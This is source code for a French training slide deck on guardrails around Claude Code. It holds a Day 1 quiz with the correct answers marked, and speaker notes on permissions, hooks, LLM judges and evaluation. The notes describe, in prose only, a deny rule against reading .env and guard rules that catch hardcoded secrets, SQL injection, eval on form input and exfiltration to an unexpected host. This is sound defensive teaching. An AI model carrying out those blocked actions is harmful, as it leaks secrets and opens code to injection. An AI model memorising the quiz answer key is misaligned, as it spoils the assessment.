      <Timer id="restit-a2" minutes={8} label="Restitution A2" cls={A.right} style={dl(200)} />
      <Callout tone="green" icon="bulb" title="À retenir" size={23} cls={A.right} style={dl(350)}>
        Contraindre, vérifier, boucler, mesurer : le modèle peut se tromper, le système autour ne laisse pas passer l’erreur.
      </Callout>
    </div>
  </Frame>
);

// ─── QCM du Jour 1 ──────────────────────────────────────────────────────────
const M3_Qcm: Page = () => (
  <Frame mod={3} kind="qcm">
    <Title>QCM du Jour 1</Title>
    <QuizSeries y={190}>
      <QuizQ q="Le code généré ne doit jamais contenir de secret. Le garde-fou adapté :" explain="Ce qui doit être vrai à chaque fois passe par du code : une règle de garde ou un hook qui bloque. Une consigne réduit le risque sans le supprimer.">
        <QOpt>une consigne explicite dans le prompt système, répétée dans CLAUDE.md</QOpt>
        <QOpt ok>une règle déterministe (garde, hook) qui bloque l’écriture</QOpt>
        <QOpt>un juge LLM qui note chaque fichier et refuse sous 3 / 4</QOpt>
        <QOpt>des exemples few-shot de code sans secret</QOpt>
      </QuizQ>
      <QuizQ q="Les sorties structurées garantissent…" explain="La forme : un JSON valide et conforme au schéma, sans champ en trop. Pas la justesse des valeurs : un téléphone peut être inventé dans le bon format. D’où les couches suivantes du harnais.">
        <QOpt>que les valeurs extraites sont exactes, puisque le schéma les contraint</QOpt>
        <QOpt>un JSON valide, mais pas forcément conforme au schéma</QOpt>
        <QOpt>que le modèle ne peut plus inventer de champ ni de valeur</QOpt>
        <QOpt ok>un JSON conforme au schéma fourni, pas la justesse des valeurs</QOpt>
      </QuizQ>
      <QuizQ q="Dans la boucle générer → vérifier → corriger, on renvoie au modèle…" explain="Les erreurs exactes, mot pour mot. Un résumé perd l’information utile ; un journal brut de 2 000 lignes la noie ; un simple compte ne dit pas quoi corriger.">
        <QOpt ok>la sortie exacte de la garde et des tests : règle, fichier, ligne, attendu</QOpt>
        <QOpt>un résumé des erreurs rédigé par un second appel au modèle</QOpt>
        <QOpt>le journal complet de la compilation et des tests, sans filtrer</QOpt>
        <QOpt>seulement le nombre de tests en échec, pour économiser des jetons</QOpt>
      </QuizQ>
      <QuizQ q="Votre prompt commence par un identifiant de requête unique. Conséquence ?" explain="Le cache repose sur un préfixe identique : un identifiant unique en tête rend chaque préfixe différent, le cache ne sert jamais.">
        <QOpt>le cache sert quand même : il ignore les premières lignes</QOpt>
        <QOpt>le cache ne sert qu’aux requêtes du même utilisateur</QOpt>
        <QOpt ok>le préfixe change à chaque appel : le cache ne sert jamais</QOpt>
        <QOpt>l’API renvoie une erreur 400 : le préfixe doit être stable</QOpt>
      </QuizQ>
      <QuizQ q="Avant de faire confiance à un juge LLM…" explain="Constance, modèle plus fort et justifications sont de bonnes pratiques, mais elles ne prouvent pas que les notes sont justes. Seule la comparaison avec un jugement humain le mesure ; en cas de désaccord, on corrige la grille.">
        <QOpt ok>on compare ses notes à celles d’un humain sur 20 à 30 cas</QOpt>
        <QOpt>on lui fait noter deux fois le même code et on vérifie qu’il donne la même note</QOpt>
        <QOpt>on prend un modèle plus puissant que celui qui a généré le code</QOpt>
        <QOpt>on lui demande de justifier chaque note par une citation du code</QOpt>
      </QuizQ>
      <QuizQ q="Votre v3 fait 24 / 24 aux tests et 9 / 12 à l’évaluation. Vous…" explain="On analyse d’abord : erreur du prompt, des règles ou du jeu ? Des exemples taillés pour les cas ratés font monter le score sans améliorer le système (surapprentissage du jeu).">
        <QOpt>passez en production : les tests unitaires font foi</QOpt>
        <QOpt>passez à Sonnet partout : un modèle plus fort réglera les 3 cas</QOpt>
        <QOpt>ajoutez des exemples taillés pour les 3 cas ratés, puis re-mesurez</QOpt>
        <QOpt ok>analysez les 3 échecs, corrigez une seule chose, re-mesurez sans toucher au jeu</QOpt>
      </QuizQ>
    </QuizSeries>
  </Frame>
);

// ─── Bilan du Jour 1 ────────────────────────────────────────────────────────
const M3_BilanJ1: Page = () => (
  <Frame mod={3} kind="synthese">
    <Title>Bilan du Jour 1</Title>
    <Lede>Ce que vous avez construit aujourd’hui sert de socle à tout le Jour 2.</Lede>
    <div style={{ position: 'absolute', left: 120, top: 262, width: 1680, display: 'grid', gridTemplateColumns: 'repeat(3, minmax(0, 1fr))', gap: 24 }}>
      <Card icon="note" tone="blue" title="Des prompts mesurés" size={23} pad={24} cls={A.in} style={dl(100)}>
        Structurés en XML, avec exemples choisis par le code, versionnés et notés sur les mêmes tests.
      </Card>
      <Card icon="shield" tone="navy" title="Un harnais" size={23} pad={24} cls={A.in} style={dl(200)}>
        Contrat, garde, boucle de correction, juge : l’erreur du modèle ne passe plus en silence.
      </Card>
      <Card icon="chart" tone="violet" title="Une évaluation" size={23} pad={24} cls={A.in} style={dl(300)}>
        12 cas de référence, un rapport, une décision chiffrée sur le prompt et le modèle.
      </Card>
    </div>
    <div style={{ position: 'absolute', left: 120, top: 560, width: 1680, display: 'grid', gridTemplateColumns: 'minmax(0, 1fr) 640px', gap: 30 }}>
      <Callout tone="teal" icon="calendar" title="Demain" size={24} cls={A.in} style={dl(500)}>
        On branche l’extraction sur l’interface web par l’API et le tool use, puis on confie le dépôt à Claude Code, encadré par vos garde-fous.
      </Callout>
      <Callout tone="green" icon="git" title="Avant de partir" size={24} cls={A.in} style={dl(600)}>
        Commitez votre travail. En retard ? <Ic>reprise A2.5</Ic> demain matin.
      </Callout>
    </div>
  </Frame>
);

// @@PAGES-BEGIN
export const __pages = [M3_Section, M3_Familles, M3_Couches, M3_Contrat, M3_Permissions, M3_Garde, M3_GardeSortie, M3_Boucle, M3_BoucleCode, M3_Hooks, M3_Juge, M3_Eval, M3_A2, M3_A2Etapes, M3_Pause, M3_A2Eval, M3_Restit, M3_Qcm, M3_BilanJ1];
// @@PAGES-END

// @@NOTES-BEGIN
export const __notes = [
  `⏱ 1 min · SECTION MODULE 3 · J1 12:30

OBJECTIF — Annoncer le cœur du Jour 1 : le harnais autour du modèle.

DIRE — « Ce matin, vous avez donné une mémoire à Claude Code et amélioré vos prompts. Mais même le meilleur prompt se trompe parfois. Cet après-midi, on construit ce qui attrape l’erreur : un contrat, des permissions, une garde, des hooks qui font corriger, un juge, et une évaluation. »

TRANSITION — « Première distinction, la plus importante. »`,
  `⏱ 2 min · DEUX FAMILLES (1 beat)

OBJECTIF — Distinguer garde-fous probabilistes et déterministes et donner la règle de décision.

DIRE — « À gauche, les garde-fous probabilistes : on prie le modèle de faire attention, par des consignes, des exemples, un juge. Utile, souple, jamais sûr à cent pour cent. À droite, les déterministes : du code qui vérifie, à chaque exécution. »
→ beat 1 « La règle : ce qui doit être vrai à chaque fois passe par du code. Ce qui relève du jugement passe par une consigne, un juge, puis un humain. »

TRANSITION — « Concrètement, un harnais empile cinq couches. »`,
  `⏱ 2 min · CINQ COUCHES (5 beats)

OBJECTIF — Donner le modèle mental des couches successives.

DIRE — « Aucune couche n’est parfaite, mais leurs trous ne s’alignent pas. »
→ beat 1 « Le contrat attrape la forme. »
→ beat 2 « Les contraintes, ce que le modèle n’a pas le droit de faire ou de décider : par exemple, ce n’est pas lui qui fixe la priorité. »
→ beat 3 « La vérification automatique : tests, linter, garde. »
→ beat 4 « Le juge, pour ce qui demande du jugement. »
→ beat 5 « Et l’humain, pour le contexte que personne n’a écrit, et la responsabilité. »

TRANSITION — « Commençons par la couche 1. »`,
  `⏱ 2 min · LE CONTRAT

OBJECTIF — Montrer qu’un seul schéma sert au modèle, au code et aux tests.

DIRE — « Voici le schéma de la demande qualifiée. additionalProperties false : aucun champ inventé. Des énumérations fermées pour le type et la priorité. Ce même fichier va au modèle, par output_config ou --json-schema ; au code, qui valide à la réception ; et aux tests. »

DIRE — « Le piège : une priorité en texte libre. “Très urgent” ne se vérifie pas ; P1 se vérifie. »

TRANSITION — « Couche 2 : les contraintes. Dans Claude Code, ce sont les permissions. »`,
  `⏱ 3 min · PERMISSIONS

OBJECTIF — Montrer allow / ask / deny et les modes de permission : la couche « contraintes » du harnais, côté Claude Code.

DIRE — « Trois listes : ce qu’il fait seul, ce qu’il doit demander, ce qui est interdit. Les refus l’emportent toujours. Ici : il lance nos scripts et lit le diff seul, il demande avant de commiter, il ne lit jamais .env et ne pousse jamais. »

DIRE — « À droite, les modes : par défaut il demande, Plan il lit sans rien modifier, Accepter les modifications il écrit sans demander, et sans permissions… seulement dans un bac à sable isolé, c’est le bonus Docker. »

TRANSITION — « Couche 3 : la vérification automatique. La garde d’abord. À vous de trouver les défauts. »`,
  `⏱ 3 min · TROUVER LE DÉFAUT (4 beats, vote oral)

OBJECTIF — Faire nommer quatre défauts que la garde doit bloquer.

DIRE — « Quatre extraits générés par un agent pressé. Pour chacun, dites-moi le défaut. »
→ beat 1 « Un jeton en dur : secret-en-dur. »
→ beat 2 « Une requête SQL concaténée : injection SQL. »
→ beat 3 « Un eval sur une donnée du formulaire : exécution de code arbitraire. »
→ beat 4 « Un envoi réseau vers un site non prévu : exfiltration. »

ANIMATION — Laisser chercher avant chaque clic. Ce sont exactement les quatre cas du dossier garde/cas/ de l’Atelier 2.

TRANSITION — « Et ce que la garde répond doit être utile. »`,
  `⏱ 2 min · UNE SORTIE RÉINJECTABLE

OBJECTIF — Montrer qu’un message d’erreur précis est la moitié du garde-fou.

DIRE — « À gauche, un message que je vois souvent : “le code n’est pas conforme”. Inutilisable, pour vous comme pour Claude. À droite : la règle, le fichier, la ligne, et ce qui est attendu. Ce texte, on va le renvoyer tel quel au modèle dans la boucle. »

TRANSITION — « Justement, la boucle. »`,
  `⏱ 2 min · LA BOUCLE (3 beats)

OBJECTIF — Expliquer la boucle générer → vérifier → corriger avec une limite.

DIRE — « On génère, on vérifie. »
→ beat 1 « Si ça échoue, on renvoie les erreurs exactes, et on recommence. »
→ beat 2 « Si tout est vert, on garde le code, et on journalise le nombre de tours. »
→ beat 3 « Si trois tours ne suffisent pas, on s’arrête et on escalade vers un humain. Une boucle sans limite brûle du temps et des jetons. Claude Code fait exactement ça quand un hook lance les tests après chaque modification. »

TRANSITION — « Vous la coderez. Trois trous. »`,
  `⏱ 3 min · LA BOUCLE EXPLIQUÉE (4 clics)

OBJECTIF — Comprendre la boucle générer → vérifier → corriger, puis faire le lien avec le hook PostToolUse de Claude Code que l’on écrira en atelier. Pas de question posée au groupe : chaque réponse s’affiche au clic, avec sa raison.

DIRE — « Voici la troisième couche en action : le modèle écrit, la garde et les tests vérifient, et si ça échoue, on lui renvoie l’erreur pour qu’il corrige. Trois décisions font la différence entre une boucle utile et une boucle qui tourne pour rien. »

→ beat 1 — « Un : on s’arrête dès que tout est vert. r.ok(), c’est la garde ET les tests. »

→ beat 2 — « Deux : ce qu’on renvoie au modèle, c’est la sortie exacte, mot pour mot : le nom du test, l’attendu, l’obtenu. Si on renvoie “ça ne marche pas”, il devine. »

→ beat 3 — « Trois : une limite. Après trois tours, on s’arrête et on rend tout l’historique à un humain. Pas de boucle infinie, pas de facture sans fin. »

→ beat 4 — « Et la bonne nouvelle : dans Claude Code, vous n’écrivez pas cette boucle. Un hook PostToolUse lance la garde et les tests après chaque modification ; s’ils échouent, leur sortie revient à Claude, qui corrige. C’est exactement ce que vous allez brancher à l’étape A2.3. »

ANIMATION — Cette Boucle.java est fournie complète dans le dépôt : « node guichet.mjs boucle taches/tronquer-resume.md » la lance pour qui veut la voir tourner en bonus.

TRANSITION — « Et dans Claude Code, cette boucle s’écrit en deux lignes de configuration : les hooks. »`,
  `⏱ 3 min · HOOKS (2 beats)

OBJECTIF — Expliquer PreToolUse / PostToolUse et le code de sortie 2 : la vérification automatique, à chaque modification.

DIRE — « Un hook est une commande lancée par Claude Code à un moment précis. Elle ne dépend pas de la bonne volonté du modèle. »
→ beat 1 « Avant un Write ou un Edit, un script lit l’appel prévu. S’il sort avec le code 2, l’action est bloquée et son message est renvoyé à Claude. C’est comme ça qu’on bloque un secret. »
→ beat 2 « Après la modification, la garde tourne ; si elle échoue, Claude voit la sortie et corrige. C’est la boucle de la page précédente, sans l’écrire. Il existe d’autres événements : début de session, envoi d’un prompt, fin de tour. »

TRANSITION — « Quatrième couche : le juge. »`,
  `⏱ 2 min · JUGE LLM (2 beats)

OBJECTIF — Présenter le juge LLM, ses biais, et l’obligation de le calibrer.

DIRE — « Pour ce qu’un test ne voit pas, un modèle note selon une grille que vous écrivez, avec une justification qui cite le code, et une sortie structurée. »
→ beat 1 « Ses biais : il aime les réponses longues, la première option, parfois son propre style, et un commentaire habile dans le code peut l’influencer. »
→ beat 2 « Donc on le calibre : vingt à trente cas notés par vous et par lui. En cas de désaccord, on corrige la grille. Et il ne garantit ni la sécurité ni la justesse. »

TRANSITION — « Dernière couche transverse : l’évaluation. »`,
  `⏱ 2 min · ÉVALUER (2 beats)

OBJECTIF — Montrer une évaluation par champ et la manière de lire un écart.

DIRE — « Douze demandes de référence, un score par champ, plusieurs versions côte à côte. »
→ beat 1 « Règle d’or : le jeu est figé. On ne retire jamais un cas raté ; on en ajoute. »
→ beat 2 « Et on lit l’écart : ici, passer à Sonnet rapporte un cas sur la priorité pour un temps doublé, alors que le prompt v3 avait rapporté bien plus. Ces chiffres sont des illustrations : vous mesurerez les vôtres. »

TRANSITION — « À vous. Atelier 2. »`,
  `⏱ 2 min · BRIEF ATELIER 2 (minuteur 85 min)

OBJECTIF — Lancer l’atelier : contrat, permissions et garde, hooks, juge.

DIRE — « Quatre étapes, une par couche. Le contrat et sa validation, écrite par Claude Code après un plan. Les permissions et deux règles de garde. Les hooks : l’un bloque les secrets, l’autre lance la garde après chaque modification ; puis vous confiez une tâche à Claude sous ces hooks, et vous comptez les tours. Et le juge. Points d’étape à 13 h 15, 13 h 40 et 14 h 05. »

ANIMATION — Lancer le minuteur. Blocages fréquents : hook qui ne bloque pas (code de sortie 1 au lieu de 2, ou matcher qui ne correspond pas) ; hooks invisibles (relancer la session, vérifier /hooks) ; règle de garde trop large qui attrape aussi le code sain (garde sur le code ET garde --cas).

TRANSITION — « Le détail des étapes. »`,
  `⏱ 1 min · ÉTAPES DE L’ATELIER 2

OBJECTIF — Montrer les étapes, les durées et les reprises.

DIRE — « Même principe que ce matin : verifier pour savoir si l’étape est réussie, reprise si vous êtes en retard au point d’étape. »

ANIMATION — Laisser cette page ou le brief affichés pendant l’atelier.

TRANSITION — « Pause à 14 h 20. »`,
  `⏱ 10 min · PAUSE · J1 14:20

OBJECTIF — Vraie pause, loin de l’écran.

ANIMATION — Lancer le minuteur.

TRANSITION — « Mini-évaluation, quarante minutes. »`,
  `⏱ 2 min · BRIEF MINI-ÉVALUATION (minuteur 40 min)

OBJECTIF — Lancer la mesure sur les 12 cas de référence.

DIRE — « Quatre mesures : votre prompt v1 et v3, avec Haiku puis Sonnet. Puis vous ouvrez les cas ratés et vous les classez : erreur du prompt, des règles ou du jeu. Vous corrigez une seule chose, vous re-mesurez. Interdiction de retirer un cas. »

ANIMATION — Avec l’API, comptez 1 à 3 secondes par cas (4 en parallèle) : 12 cas par mesure, 4 mesures, moins de deux minutes et quelques centimes (Haiku moins d’un centime par mesure, Sonnet environ 7 centimes). Plafond atteint : --moteur claude-cli (3 à 7 s par cas). Réseau coupé : MOTEUR=simu rejoue des réponses enregistrées (scores fixes, l’exercice d’analyse reste valable).

TRANSITION — « On regarde vos rapports. »`,
  `⏱ 8 min · RESTITUTION ATELIER 2 (2–3 volontaires)

OBJECTIF — Tirer les leçons : déterministe pour le certain, mesure pour décider.

DIRE — « Deux ou trois volontaires : votre rapport, et une règle de garde qui vous a surpris. »

ANIMATION — Insister sur la demande n° 11 : ceux qui l’ont laissée passer sans règle métier comprendront l’Atelier 3.

TRANSITION — « Vérifions ce qui reste de la journée : QCM. »`,
  `⏱ 6 min · QCM DU JOUR 1 (vote oral)

OBJECTIF — Ancrer les notions du jour.

DIRE — « Six questions, vote à voix haute, je clique la réponse majoritaire. »

ANIMATION — Une minute par question. Expliquer brièvement les erreurs majoritaires.

TRANSITION — « Le bilan. »`,
  `⏱ 4 min · BILAN DU JOUR 1

OBJECTIF — Récapituler et annoncer le Jour 2.

DIRE — « Aujourd’hui : une mémoire pour Claude Code, des prompts mesurés, un harnais complet, permissions et hooks compris, et une évaluation. Demain matin : une Skill, un serveur MCP et la boucle d’outils du pipeline ; demain après-midi, une équipe d’agents sur le dépôt. Commitez votre travail ; si vous êtes en retard, reprise A2.5 demain matin. Merci et à demain. »

TRANSITION — Fin du Jour 1.`,
];
// @@NOTES-END
